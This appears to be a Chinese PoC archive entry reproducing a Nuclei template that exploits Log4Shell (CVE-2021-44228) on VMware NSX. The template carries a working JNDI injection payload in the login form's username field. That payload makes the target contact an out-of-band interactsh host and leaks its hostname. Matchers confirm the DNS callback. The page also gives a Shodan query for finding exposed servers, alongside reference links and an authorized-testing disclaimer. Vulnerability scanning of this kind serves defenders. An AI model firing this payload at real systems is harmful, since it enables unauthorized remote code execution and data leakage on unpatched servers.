---
title: 'vmware-nsx-log4j-rce: VMware NSX - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: VMware NSX
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-nsx-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/ukS3-nND1FVqfkYys5vPeDdj08klcodQiNELDU0tvvonohI774CiGLuTn-NE6i9fn2BWt3NGXZ38ilnF6WIRNEprSekIorG718RAHEd_gPfnjC0TFAy4w22yFw
references:
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://blogs.vmware.com/security/2021/12/investigating-cve-2021-44228-log4shell-vulnerability.html
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://knowledge.broadcom.com/external/article/316657/detecting-preventing-cve202144228-log4s.html
- https://github.com/UberGuidoZ/VMware_Log4J
- https://kb.vmware.com/s/article/87086
- https://blogs.vmware.com/security/2021/12/demo-mitigating-log4shell-cve-2021-44228-with-nsx.html
- https://www.stevenbright.com/2021/12/vmsa-2021-0028-vmwares-response-to-apache-log4j-remote-code-execution-vulnerability-cve-2021-44228/
- https://cve.imfht.com/poc_detail/89322cd49afaf8b929a03c74451841a87d6d2615
- https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-174a
---

# vmware-nsx-log4j-rce: VMware NSX - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ukS3-nND1FVqfkYys5vPeDdj08klcodQiNELDU0tvvonohI774CiGLuTn-NE6i9fn2BWt3NGXZ38ilnF6WIRNEprSekIorG718RAHEd_gPfnjC0TFAy4w22yFw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware NSX
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware NSX is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-nsx-log4j-rce

info:
  name: VMware NSX - Remote Code Execution (Apache Log4j)
  author: DhiyaneshDK
  severity: critical
  description: VMware NSX is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://kb.vmware.com/s/article/87086
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"vmw_nsx_logo-black-triangle-500w.png"
  tags: cve,cve2021,rce,jndi,log4j,graylog,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        @timeout: 20s
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/login.jsp

        username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}&password=admin&submit=

    matchers-condition: and
    matchers:
      - type: word
        part: location
        words:
          - '/login.jsp?login_error=1'

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 490a004630440220184647e685797a83fd2d41d6a3b0e83da0cf14be252e5171081552d5d99f192202207c4b802cc47cd2770fc616d4aee85fb37495dd0ea6eda33c662e1fc84d34ff9f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-nsx-log4j-rce-vmware-nsx-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_vmware-nsx-log4j-rce-vmware-nsx-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-nsx-log4j-rce.yaml
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://blogs.vmware.com/security/2021/12/investigating-cve-2021-44228-log4shell-vulnerability.html
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://knowledge.broadcom.com/external/article/316657/detecting-preventing-cve202144228-log4s.html
- https://github.com/UberGuidoZ/VMware_Log4J
- https://kb.vmware.com/s/article/87086
- https://blogs.vmware.com/security/2021/12/demo-mitigating-log4shell-cve-2021-44228-with-nsx.html
- https://www.stevenbright.com/2021/12/vmsa-2021-0028-vmwares-response-to-apache-log4j-remote-code-execution-vulnerability-cve-2021-44228/
- https://cve.imfht.com/poc_detail/89322cd49afaf8b929a03c74451841a87d6d2615
- https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-174a
